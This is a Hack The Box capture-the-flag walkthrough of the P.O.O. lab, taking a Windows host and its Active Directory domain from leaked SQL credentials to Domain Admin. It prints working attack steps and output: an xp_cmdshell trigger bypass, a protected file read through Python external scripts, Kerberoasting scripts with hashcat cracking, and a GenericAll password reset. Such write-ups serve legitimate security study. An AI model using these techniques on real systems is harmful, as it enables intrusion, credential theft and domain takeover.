# Hack The Box — P.O.O. (Complete Walkthrough)

**Target:** `10.13.38.11`  
**Host:** `COMPATIBILITY`  
**AD domain:** `intranet.poo`  
**Outcome:** **5/5 flags recovered** from the live lab instance  
**Scope:** Authorized Hack The Box lab only

> This guide documents the attack chain **we actually verified**. The descriptions explain what each command demonstrates. Do not reuse the credential or administrative-changing techniques on systems you do not own or have explicit permission to test.

## TL;DR: Attack chain

```text
IIS 10.0 / HTTP :80
  |
  +-- Exposed .DS_Store --> discovered /dev/ paths
  |     +-- poo_connection.txt --> SQL credentials + Flag 1
  |
MSSQL :1433 (external_user)
  |
  +-- Linked server POO_CONFIG (internal_user)
        +-- Linked back to POO_PUBLIC (sa) --> Flag 2
              |
              +-- xp_cmdshell --> MSSQL service identity
              +-- Python external scripts --> read protected web.config
                    +-- reused Administrator password
                          +-- HTTP Basic /admin/ --> Flag 3
                          +-- IPv6 WinRM :5985 --> local Administrator --> Flag 4
                                |
                                +-- Domain enumeration
                                +-- SYSTEM Kerberos service-ticket request
                                      +-- p00_adm SPN (RC4)
                                      +-- offline Kerberoasting
                                      +-- p00_adm password
                                            +-- P00 Help Desk GenericAll over mr3ks
                                                  +-- Reset mr3ks password
                                                  +-- DC C$ access
                                                  +-- mr3ks Desktop --> Flag 5
```

## All five verified flags

| # | Where it was recovered | Flag |
|---|---|---|
| 1 | Exposed development SQL configuration | `POO{REDACTED}` |
| 2 | SQL flag table after linked-server escalation | `POO{REDACTED}` |
| 3 | IIS `/admin/`, after recovering its Basic authentication password | `POO{REDACTED}` |
| 4 | Local Administrator desktop on `COMPATIBILITY` | `POO{REDACTED}` |
| 5 | `mr3ks` desktop on the Domain Controller | `POO{REDACTED}` |

---

## 1. Enumerate the target

Start with basic service discovery:

```bash
sudo nmap -sVC 10.13.38.11
```

Our scan identified:

| Port | Service | Observation |
|---|---|---|
| TCP 80 | HTTP | Microsoft IIS 10.0 |
| TCP 1433 | MSSQL | Microsoft SQL Server 2017, 14.0.2056 |

**Why it matters:** IIS might expose information about the application; SQL Server could provide a second point of entry. Enumeration determines which attack surfaces actually exist instead of guessing.

### Exposed `.DS_Store` metadata

```bash
curl -i http://10.13.38.11/.DS_Store
```

`.DS_Store` is metadata produced by macOS Finder. It can list directory and file names even when no web directory index is shown. We parsed the actual leaked metadata and found `admin`, `dev`, and nested folders; importantly, we **did not guess** the following directory names:

```text
/dev/304c0c90fbc6520610abbf378e2339d1/
/dev/dca66d38fd916317687e1390a420c3fc/
```

The nested `.DS_Store` files referenced directories including `db`, `src`, `core`, and `include`.

**General lesson:** Look for exposed metadata and configuration artifacts first; simple disclosure can lead to credential access.

---

## 2. Obtain SQL credentials and Flag 1

We found a known database connection file in the second development directory:

```bash
curl -sS \
  http://10.13.38.11/dev/dca66d38fd916317687e1390a420c3fc/db/poo_connection.txt
```

Relevant verified contents:

```ini
SERVER=10.13.38.11
USERID=external_user
DBNAME=POO_PUBLIC
USERPWD=#p00Public3xt3rnalUs3r#
```

It also contained:

```text
POO{REDACTED}
```

**Flag 1 recovered.**

This is a **sensitive-file information disclosure**: a publicly served development text file revealed database credentials.

> We later compared the corresponding `poo_connection.txt` files in both development directories with `fc /b`; the contents were identical. There was no need to repeat that branch.

---

## 3. Exploit SQL linked-server trust to become `sa` (Flag 2)

Connect using the discovered SQL login:

```bash
impacket-mssqlclient 'external_user@10.13.38.11' -db POO_PUBLIC
```

Enter the password from the connection file when prompted.

### Understand the SQL identity chain

Our SQL enumeration showed a linked server named `COMPATIBILITY\POO_CONFIG`. In the Impacket SQL prompt:

```text
use_link [COMPATIBILITY\POO_CONFIG]
```

We observed the SQL identity `internal_user`. That instance linked back to the public SQL instance:

```text
use_link [COMPATIBILITY\POO_PUBLIC]
```

The identity on the second hop was `sa`.

Confirm with a **fresh query**:

```sql
SELECT SYSTEM_USER AS login_name,
       IS_SRVROLEMEMBER('sysadmin') AS is_sysadmin;
```

**Observed:** `sa`, `1`.

The relevant problem was misconfigured **linked-server security context mapping**:

```text
external_user @ POO_PUBLIC
   -> internal_user @ POO_CONFIG
       -> sa @ POO_PUBLIC
```

A linked server lets SQL Server execute queries against another instance. Whether that is safe depends on which credentials the link uses. A low-privilege account must not be able to follow a path that maps back to `sa`.

We found and queried a SQL flag table, recovering:

```text
POO{REDACTED}
```

**Flag 2 recovered.**

### Working SQL client syntax

The backslash in the linked-server name matters; the syntax that worked in our Impacket client was:

```text
use_link [COMPATIBILITY\POO_CONFIG]
use_link [COMPATIBILITY\POO_PUBLIC]
```

Our first long-running Impacket session later stopped returning the correct query results. A **fresh connection**, followed by the same two links, resolved it. We verified each context using distinct marker queries (`111222`, `333444`, `555666`) before continuing.

---

## 4. From SQL sysadmin to Windows command execution

SQL `sa` is **not automatically Windows Administrator**. We used `xp_cmdshell` to determine the operating-system identity associated with the SQL Server service.

A server-level DDL trigger named `ALERT_xp_cmdshell` blocked enabling the feature when it detected the literal strings `sp_configure` and `xp_cmdshell` together in the configuration SQL. In this specific lab, we constructed the option name dynamically so the trigger's string check did not match:

```sql
EXEC ('EXEC (''DECLARE @cfg sysname = N''''xp_'''' + N''''cmdshell''''; EXEC sys.sp_configure N''''show advanced options'''', 1; RECONFIGURE; EXEC sys.sp_configure @cfg, 1; RECONFIGURE;'') AT [COMPATIBILITY\POO_PUBLIC]') AT [COMPATIBILITY\POO_CONFIG];
```

With the `sa` linked context selected:

```text
xp_cmdshell whoami
xp_cmdshell whoami /priv
```

The observed Windows identity was:

```text
nt service\mssql$poo_public
```

The service token had `SeImpersonatePrivilege` enabled, but **we had not obtained local SYSTEM**. Attempts to stage a PrintSpoofer payload were prevented by Microsoft Defender *before execution*, so this did **not** prove the vulnerability worked or failed on the machine. We stopped that path instead of treating blocked transfers as exploitation results.

**Lesson:** Always distinguish the SQL login, its mapped SQL permissions, and the Windows account actually executing external commands.

---

## 5. A different SQL execution identity reveals `web.config`

We knew the web root contained:

```text
C:\inetpub\wwwroot\web.config
```

But:

```text
xp_cmdshell type C:\inetpub\wwwroot\web.config
```

returned:

```text
Access is denied.
```

The key insight was to check a **different execution mechanism**. SQL Server Machine Learning Services allowed Python external scripts:

```sql
SELECT name, value_in_use
FROM sys.configurations
WHERE name = 'external scripts enabled';
```

**Observed:** `1`.

First verify Python and reliable result delivery:

```sql
EXEC sp_execute_external_script
    @language=N'Python',
    @script=N'import pandas as pd; OutputDataSet=pd.DataFrame({"marker":["PYTHON_OK_42"]})'
WITH RESULT SETS ((marker NVARCHAR(50)));
```

**Observed:** `PYTHON_OK_42`.

### Read the protected file through Python

The following query returns one file line per SQL row, avoiding truncation:

```sql
EXEC sp_execute_external_script
    @language=N'Python',
    @script=N'import pandas as pd; s=open(r"C:\inetpub\wwwroot\web.config",encoding="utf-8-sig").read(); OutputDataSet=pd.DataFrame([(i+1,x) for i,x in enumerate(s.splitlines())],columns=["line_no","line_text"])'
WITH RESULT SETS ((line_no INT, line_text NVARCHAR(512)));
```

**CONFIRMED:** Python could read the file that `xp_cmdshell` could not. The Python environment reported a different account context (`POO_PUBLIC01`); environment variables alone are not definitive token proof, but file access was directly demonstrated.

The actual XML contained a **commented-out** forms authentication block with:

```xml
<authentication mode="Forms">
    <forms name="login" loginUrl="/admin">
        <credentials passwordFormat="Clear">
            <user
                name="Administrator"
                password="EverybodyWantsToWorkAtP.O.O."
            />
        </credentials>
    </forms>
</authentication>
```

**Crucial distinction:** It was inside an XML comment, so this did not mean IIS was currently using Forms authentication. It was only evidence of an exposed credential pair.

---

## 6. Verify Basic authentication and recover Flag 3

We already knew `/admin/` returned HTTP 401 with a Basic authentication challenge. We tested **one specific credential pair**, not a list of guessed passwords:

```bash
curl --basic -i \
  -u 'Administrator:EverybodyWantsToWorkAtP.O.O.' \
  'http://10.13.38.11/admin/'
```

**Observed:** HTTP `200 OK` and:

```text
POO{REDACTED}
```

**Flag 3 recovered.**

This verified the credential for the **IIS Basic authentication endpoint**, not yet Windows or Active Directory. We kept those authentication boundaries separate.

---

## 7. Enumerate IPv6 and reach local Administrator (Flag 4)

Our original network scan used IPv4. From SQL command execution:

```text
xp_cmdshell ipconfig
```

The target itself reported:

```text
IPv4: 10.13.38.11
IPv6: dead:beef::1001
Additional IPv6: dead:beef::6f96:264b:4a28:90d1
Internal IPv4: 172.20.128.101
```

Because `dead:beef::1001` was directly reported on the **same target host**, we could check it without expanding to a new system.

Check the Kali route:

```bash
ip -6 route get dead:beef::1001
```

**Observed:** routed through HTB VPN `tun0`.

Then check exactly two WinRM ports:

```bash
nmap -6 -Pn -sT -n -p 5985,5986 --reason dead:beef::1001
```

**Observed:** TCP `5985` open; TCP `5986` filtered.

Validate the HTTP endpoint:

```bash
curl -g -i --noproxy '*' \
  'http://[dead:beef::1001]:5985/wsman'
```

**Observed:** HTTP `405` with `Allow: POST`, consistent with WinRM.

Evil-WinRM used a hostname mapped to the authorized IPv6 address:

```bash
echo 'dead:beef::1001 poo-winrm-v6' | sudo tee -a /etc/hosts
evil-winrm -i poo-winrm-v6 -u Administrator
```

Enter the previously recovered IIS password when prompted.

**Observed:** WinRM connection succeeded. In PowerShell:

```powershell
whoami
hostname
whoami /groups
```

Returned:

```text
compatibility\administrator
COMPATIBILITY
BUILTIN\Administrators
Mandatory Label\High Mandatory Level
```

We had now verified a **high-integrity local Administrator** session on `COMPATIBILITY`.

Read the fourth flag:

```powershell
Get-Content C:\Users\Administrator\Desktop\flag.txt
```

Result:

```text
POO{REDACTED}
```

**Flag 4 recovered.**

**Lesson:** Investigate both IPv4 and IPv6, but only addresses confirmed to belong to the scoped target.

---

## 8. Investigate Active Directory account relationships

The host was domain joined to `intranet.poo`. Read-only account and group enumeration showed:

```text
p00_dev   -> Domain Users
p00_adm   -> Domain Users, P00 Help Desk
mr3ks     -> Domain Admins
```

Useful commands (via the domain-joined host):

```powershell
net user p00_dev /domain
net user p00_adm /domain
net group 'P00 Help Desk' /domain
net group 'Domain Admins' /domain
```

We inspected the directory's access control entries for those specific objects. The important observation on `mr3ks` was:

```text
TARGET=mr3ks
ACE=Allow RIGHTS=GenericAll INHERITED=False
```

The ACE belonged to `P00 Help Desk` (group SID `S-1-5-21-2413924783-1155145064-2969042445-1108`).

**What `GenericAll` means:** The group was granted broad control over the `mr3ks` AD user object. **But finding an ACE is not the same as possessing the group's identity.** Our Windows session was local Administrator, not `p00_adm`. We needed `p00_adm` credentials to exercise the delegated permission.

---

## 9. Discover a Kerberoastable SPN owned by `p00_adm`

Our targeted domain SPN query, run under the local machine's SYSTEM context, revealed:

```text
CN=p00_adm,CN=Users,DC=intranet,DC=poo
    cyber_audit/intranet.poo:443
```

Why an SPN matters: a Kerberos client can request a service ticket for that service. The encrypted service-ticket body is protected with a key derived from the service account's credentials. Weak passwords can sometimes be tested **offline** against a captured ticket. This technique is called **Kerberoasting**.

The machine's SYSTEM logon session was `0x3e7`. We requested one ticket for the confirmed SPN:

```powershell
klist -li 0x3e7 get cyber_audit/intranet.poo:443
klist -li 0x3e7 tickets
```

Verified output included:

```text
Client: compatibility$ @ INTRANET.POO
Server: cyber_audit/intranet.poo:443 @ INTRANET.POO
KerbTicket Encryption Type: RSADSI RC4-HMAC(NT)
Session Key Type: AES-256-CTS-HMAC-SHA1-96
```

**Important:** The service ticket's `RC4-HMAC` encryption is what determined the offline hash mode; it is different from the AES session key.

### Export the Kerberos AP-REQ

A short PowerShell script executed as SYSTEM through a temporary scheduled task used:

```powershell
Add-Type -AssemblyName System.IdentityModel
$ticket = New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken(
    'cyber_audit/intranet.poo:443'
)
$bytes = $ticket.GetRequest()
[IO.File]::WriteAllText(
    'C:\Windows\Temp\poo-kerb.b64',
    [Convert]::ToBase64String($bytes)
)
```

We **verified** the task executed as SYSTEM, and that the ticket export returned `OK BYTES=1810`. After downloading the file using Evil-WinRM (the working method was `cd C:/Windows/Temp` followed by a relative `download poo-kerb.b64 ...`), we verified the bytes on Kali:

```bash
python3 - <<'PY'
import base64
from pathlib import Path
raw = base64.b64decode(Path('p00_adm_apreq.b64').read_text().strip(), validate=True)
print('Decoded bytes:', len(raw))
print('First 16 bytes:', raw[:16].hex())
assert len(raw) == 1810
PY
```

**Observed:** `1810` bytes, opening with `6082070e06092a864886f71201020201`.

### Parse the ticket and prepare Hashcat mode 13100

```bash
python3 - <<'PY'
import base64
from pathlib import Path
from pyasn1.codec.der import decoder
from impacket.krb5.asn1 import AP_REQ

raw = base64.b64decode(Path('p00_adm_apreq.b64').read_text().strip(), validate=True)
assert len(raw) == 1810
assert raw[15:17] == b'\x01\x00'
apreq, remaining = decoder.decode(raw[17:], asn1Spec=AP_REQ())
assert not remaining

ticket = apreq['ticket']
realm = str(ticket['realm'])
spn = '/'.join(str(x) for x in ticket['sname']['name-string'])
etype = int(ticket['enc-part']['etype'])
cipher = ticket['enc-part']['cipher'].asOctets()

print('Realm:', realm)
print('SPN:', spn)
print('Encryption type:', etype)
print('Encrypted bytes:', len(cipher))
assert realm.upper() == 'INTRANET.POO'
assert spn.lower() == 'cyber_audit/intranet.poo:443'
assert etype == 23

hashline = (
    f'$krb5tgs$23$*p00_adm${realm}$'
    f'{spn.replace(":", "~")}*$'
    f'{cipher[:16].hex()}${cipher[16:].hex()}'
)
Path('p00_adm_tgs23.hash').write_text(hashline + '\n')
print('HASH_READY')
PY
```

**Observed:** `INTRANET.POO`, `cyber_audit/intranet.poo:443`, encryption type `23`, encrypted bytes `1213`.

---

## 10. Offline password recovery: choose the right dictionary

Hashcat mode **13100** is for Kerberos TGS-REP RC4-HMAC.

On our Kali installation, Hashcat initially failed because there was no OpenCL platform (`CL_PLATFORM_NOT_FOUND_KHR`). We installed CPU support using PoCL:

```bash
sudo apt install -y pocl-opencl-icd ocl-icd-libopencl1 clinfo
hashcat -I
```

### RockYou: unsuccessful

We first verified the dictionary contained **14,344,392 lines** and ran one bounded pass:

```bash
hashcat -m 13100 -a 0 -D 1 \
  p00_adm_tgs23.hash /usr/share/wordlists/rockyou.txt
```

Result:

```text
Status: Exhausted
Recovered: 0/1
Progress: 14344385/14344385
```

This **disproved only those tested candidates**; it did not disprove the Kerberoasting path.

### Keyboard-walk dictionary: successful

The smaller SecLists dictionary had **9,608 candidates**:

```bash
wc -l /usr/share/seclists/Passwords/Keyboard-Walks/Keyboard-Combinations.txt

hashcat -m 13100 -a 0 -D 1 \
  p00_adm_tgs23.hash \
  /usr/share/seclists/Passwords/Keyboard-Walks/Keyboard-Combinations.txt
```

**Observed:** `Status: Cracked`, `Recovered: 1/1`.

Recovered `p00_adm` password:

```text
ZQ!5t4r
```

**Lesson:** A narrow wordlist matched to an account's password style can outperform a much larger generic list. We did not spray logins or run online password guesses.

---

## 11. Verify `p00_adm` authentication to AD

The Domain Controller resolved from the compromised Windows host as:

```text
DC.intranet.poo -> 172.20.128.53
```

Direct Kali connectivity to that internal IP failed (Kali's route used `eth1`, and TCP 88 timed out). We therefore authenticated **through the existing Windows foothold**, which could reach the DC.

From Evil-WinRM, a simple LDAP bind using the recovered credentials succeeded:

```powershell
$pw = 'ZQ!5t4r'
try {
    $entry = New-Object System.DirectoryServices.DirectoryEntry(
        'LDAP://DC.intranet.poo/RootDSE',
        'INTRANET\p00_adm',
        $pw,
        [System.DirectoryServices.AuthenticationTypes]::Secure
    )
    $entry.RefreshCache(@('defaultNamingContext'))
    Write-Output "AUTH_OK=$($entry.Properties['defaultNamingContext'].Value)"
}
finally {
    $pw = $null
    if ($entry) { $entry.Dispose() }
}
```

**Observed:** `AUTH_OK=DC=intranet,DC=poo`.

This was the independent, online verification of the credential recovered offline.

---

## 12. Use Help Desk `GenericAll` to take over `mr3ks`

**Warning:** This step changes a domain account password. It was performed only on the authorized, isolated HTB domain. Do not use it on systems outside your approved lab scope.

We now had all prerequisites:

1. `p00_adm` credentials verified against AD.
2. `p00_adm` was a confirmed member of `P00 Help Desk`.
3. The group had a confirmed explicit `GenericAll` ACE over `mr3ks`.
4. `mr3ks` was a confirmed member of Domain Admins.

The successful LDAP password reset was:

```powershell
$pw = 'ZQ!5t4r'
$auth = [System.DirectoryServices.AuthenticationTypes]::Secure -bor
        [System.DirectoryServices.AuthenticationTypes]::Signing -bor
        [System.DirectoryServices.AuthenticationTypes]::Sealing

$target = New-Object System.DirectoryServices.DirectoryEntry(
    'LDAP://DC.intranet.poo/CN=mr3ks,CN=Users,DC=intranet,DC=poo',
    'INTRANET\p00_adm',
    $pw,
    $auth
)

try {
    $target.RefreshCache(@('sAMAccountName'))
    Write-Output "TARGET=$($target.Properties['sAMAccountName'].Value)"

    $newPassword = 'A!9a' + [guid]::NewGuid().ToString('N')
    Write-Output 'STARTING_PASSWORD_RESET'

    $target.Invoke('SetPassword', [object[]]@($newPassword))
    $target.CommitChanges()

    $global:mr3ksCredential = [pscredential]::new(
        'INTRANET\mr3ks',
        (ConvertTo-SecureString $newPassword -AsPlainText -Force)
    )
    Write-Output 'PASSWORD_RESET_OK'
}
catch {
    Write-Output "RESET_ERROR=$($_.Exception.Message)"
}
finally {
    $target.Dispose()
    $pw = $null
}
```

Actual output:

```text
TARGET=mr3ks
STARTING_PASSWORD_RESET
PASSWORD_RESET_OK
```

We verified the newly generated password by authenticating as `mr3ks` to LDAP:

```text
MR3KS_AUTH_OK=DC=intranet,DC=poo
```

**Important implementation detail:** Evil-WinRM hung when we used interactive `Read-Host -AsSecureString`. The working version avoided the interactive prompt. The new random `mr3ks` password was held in `$mr3ksCredential` in the current PowerShell session; reconnecting would lose that variable.

---

## 13. Verify Domain Controller access and recover Flag 5

Using the newly authenticated Domain Admin credentials, we mounted the DC's administrative share:

```powershell
New-PSDrive -Name DCFLAG `
  -PSProvider FileSystem `
  -Root '\\DC.intranet.poo\C$' `
  -Credential $mr3ksCredential
```

The actual share-access check returned:

```text
DC_ADMIN_SHARE_ACCESS_OK
```

The `Administrator` desktop on the DC contained only `desktop.ini`, so we did not invent a flag path. We listed existing profiles under `DCFLAG:\Users` and found:

```text
\\DC.intranet.poo\C$\Users\mr3ks\Desktop\flag.txt
```

Finally:

```powershell
Get-Content 'DCFLAG:\Users\mr3ks\Desktop\flag.txt'
```

Actual output:

```text
POO{REDACTED}
```

**Flag 5 recovered — 5/5 complete.**

---

## 14. What was tested but did **not** solve the machine?

These dead ends are worth remembering so you do not repeat them on a similar target:

| Attempt / observation | What we actually learned |
|---|---|
| `xp_cmdshell` reading `web.config` | Access denied under the SQL Server service identity; Python external scripting was the distinct execution boundary. |
| PrintSpoofer executable staging | Defender blocked or quarantined staging. The exploit primitive itself was **not** successfully tested. |
| `gpresult /scope computer /r` | Access denied for the SQL service identity. |
| Default Servers Policy `GptTmpl.inf` | Contained only header information. |
| GPO startup and shutdown script directories | Empty. |
| `Registry.pol` | Successfully parsed 279 entries; output centered on firewall configuration, without a useful account secret in the inspected entries. |
| `quser`, `cmdkey /list`, process-owner checks | No relevant active interactive session or saved service-context credentials found. |
| RockYou password search | Exhausted its tested candidates; no match. |
| Direct Kali Kerberos request to `172.20.128.53` | Timed out due to routing/connectivity, not evidence of bad credentials. |
| Evil-WinRM interactive `Read-Host -AsSecureString` | Hung; a noninteractive script worked. |
| Reusing a malfunctioning linked SQL session | Produced misleading repeated output; reconnecting and fresh marker queries fixed result reliability. |

---

## 15. Reusable solving methodology

1. **Map services and exposed artifacts.** Enumerate what is present before attempting an exploit.
2. **Track the exact identity at every stage.** `external_user`, `internal_user`, `sa`, `MSSQL$POO_PUBLIC`, local `Administrator`, `COMPATIBILITY$`, `p00_adm`, and `mr3ks` were different security principals.
3. **Follow trust boundaries.** Linked-server credential mapping, file ACLs, IIS authentication, local Windows authentication, Kerberos service tickets, and AD object ACLs were separate boundaries.
4. **Choose the smallest discriminating test.** An identity check, result marker, targeted SPN query, or single credential verification can prove more than another wide scan.
5. **Treat failure precisely.** A blocked file read does not mean another identity cannot read it; an AV quarantine does not prove a local escalation works; a network timeout does not invalidate a password.
6. **Bound offline searches.** Count candidates, choose a specific dictionary, record cost and stop condition, and verify matches.
7. **Confirm success from real outputs.** We did not claim the fifth flag until `Get-Content` actually returned it from the Domain Controller.

## Conclusion

P.O.O. was solved by connecting several smaller weaknesses:

**Metadata disclosure → exposed SQL credentials → unsafe linked-server trust → SQL external execution → protected configuration disclosure → password reuse → IPv6 WinRM Administrator access → Kerberoasting → AD `GenericAll` abuse → Domain Controller administrative access.**

The transferable lesson is to ask at every step: **Which identity do I control, what can it reach, and what one observation would prove the next privilege transition?**

---

*Evidence-backed writeup compiled from the actual HTB P.O.O. lab commands and outputs. All five flag values were observed on the active instance.*
